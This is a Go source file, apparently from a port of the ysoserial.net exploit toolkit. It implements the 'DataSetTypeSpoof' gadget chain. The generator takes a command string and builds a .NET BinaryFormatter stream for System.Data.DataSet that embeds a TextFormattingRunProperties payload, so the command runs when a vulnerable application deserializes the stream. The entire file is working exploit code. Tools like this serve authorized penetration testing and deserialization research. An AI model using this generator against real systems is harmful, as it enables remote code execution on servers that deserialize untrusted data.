package gadgetchains

import (
	"github.com/esonhugh/ysoysoserial.net/dotnet/assemblies"
	"github.com/esonhugh/ysoysoserial.net/dotnet/enums"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
)

type DataSetTypeSpoof struct {
	*types.SerializedStream
}

func (g *DataSetTypeSpoof) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *DataSetTypeSpoof) Generate(cmd string) (ISerializedStream, error) {
	tfrp := &TextFormattingRunProperties{}
	innerStream, err := tfrp.Generate(cmd)
	if err != nil {
		return nil, err
	}
	innerBytes := innerStream.GetStream().ToBytes()

	systemData := assemblies.Versions["4.0.0.0"]["System.Data"]
	stream := types.NewSerializedStream()

	library2 := &types.BinaryLibrary{LibraryId: 2, LibraryName: "mscorlib"}
	library3 := &types.BinaryLibrary{LibraryId: 3, LibraryName: systemData.String()}

	stream.AddRecord(&types.SerializationHeaderRecord{RootId: 1, HeaderId: -1, MajorVersion: 1, MinorVersion: 0})
	stream.AddRecord(library2)
	stream.AddRecord(library3)
	stream.AddRecord(&types.ClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId: 1,
			Name:  "System.Data.DataSet, System.Data, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
			MemberNames: []string{
				"DataSet.RemotingFormat", "DataSet.DataSetName", "DataSet.Namespace", "DataSet.Prefix",
				"DataSet.CaseSensitive", "DataSet.LocaleLCID", "DataSet.EnforceConstraints", "DataSet.ExtendedProperties",
				"DataSet.Tables.Count", "DataSet.Tables_0",
			},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.Class, enums.BinaryType_String, enums.BinaryType_String, enums.BinaryType_String, enums.Primitive, enums.Primitive, enums.Primitive, enums.Object, enums.Primitive, enums.PrimitiveArray},
			AdditionalInfos: []interface{}{
				&types.ClassTypeInfo{TypeName: "System.Data.SerializationFormat", LibraryId: library3.LibraryId},
				enums.Boolean,
				enums.Int32,
				enums.Boolean,
				enums.Int32,
				enums.Byte,
			},
		},
		LibraryId: library2.LibraryId,
		MemberValues: []interface{}{
			&types.ClassWithMembersAndTypes{
				ClassInfo: &types.ClassInfo{
					ObjId:       -4,
					Name:        "System.Data.SerializationFormat",
					MemberNames: []string{"value__"},
				},
				MemberTypeInfo: &types.MemberTypeInfo{
					BinaryTypeEnums: []enums.BinaryTypeEnum{enums.Primitive},
					AdditionalInfos: []interface{}{enums.Int32},
				},
				LibraryId:    library3.LibraryId,
				MemberValues: []interface{}{int32(1)},
			},
			&types.BinaryObjectString{ObjId: 5},
			&types.MemberReference{IdRef: 5},
			&types.MemberReference{IdRef: 5},
			false,
			int32(1033),
			false,
			&types.ObjectNull{},
			int32(1),
			&types.MemberReference{IdRef: 6},
		},
	})
	stream.AddRecord(&types.ArraySinglePrimitive{
		ArrayInfo:         &types.ArrayInfo{ObjId: 6, MemberCount: int32(len(innerBytes))},
		PrimitiveTypeEnum: enums.Byte,
		Members:           innerBytes,
	})
	stream.AddRecord(&types.MessageEnd{})

	return &DataSetTypeSpoof{stream}, nil
}
